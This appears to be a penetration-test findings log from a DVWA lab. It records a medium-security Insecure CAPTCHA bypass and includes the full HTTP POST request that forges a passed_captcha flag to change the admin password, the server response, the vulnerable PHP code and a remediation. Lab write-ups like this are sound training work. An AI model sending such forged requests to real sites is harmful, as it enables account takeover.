# Findings Log — DVWA Insecure CAPTCHA, Security: Medium

## F-001 — Client-controlled passed_captcha flag bypasses protection
- Phase: exploitation
- Status: confirmed
- Severity: high
- Target/endpoint: [REDACTED_LOCAL_DVWA_URL]vulnerabilities/captcha/
- Timestamp: 2026-08-18T13:41:07Z
- Description: MEDIUM adds a `passed_captcha` check, but the flag is hidden in the client request. Posting `passed_captcha=true` with `step=2` changed the password without solving CAPTCHA.
- Evidence:
  - Password set to: `CaptchaMed20260818!`
  - Verification: fresh login with `admin / CaptchaMed20260818!` succeeded
  - Screenshot: ![CAPTCHA medium result](evidence/captcha-medium-result.png)

HTTP Request
```http
POST /dvwa/vulnerabilities/captcha/ HTTP/1.1
Host: [REDACTED_LOCAL_HOST]
Cookie: PHPSESSID=0at6jkbgenhue3c48lo0sgpmvd; security=medium
Content-Type: application/x-www-form-urlencoded

step=2&password_new=CaptchaMed20260818!&password_conf=CaptchaMed20260818!&passed_captcha=true&Change=Change&proof=captcha-medium-20260818
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...
<pre>Password Changed.</pre>
```
- Impact: Attackers can self-assert CAPTCHA completion and automate password changes.
- Remediation: Store CAPTCHA state server-side or eliminate multi-step client-controlled state.
- Vulnerable code:
```php
<input type="hidden" name="passed_captcha" value="true" />
...
if( !$_POST[ 'passed_captcha' ] ) {
    $html .= "<pre><br />You have not passed the CAPTCHA.</pre>";
```
- Why it is vulnerable: the authorization decision trusts a client-supplied hidden field.
- File/path reference: `D:\xampp\htdocs\dvwa\vulnerabilities\captcha\source\medium.php`
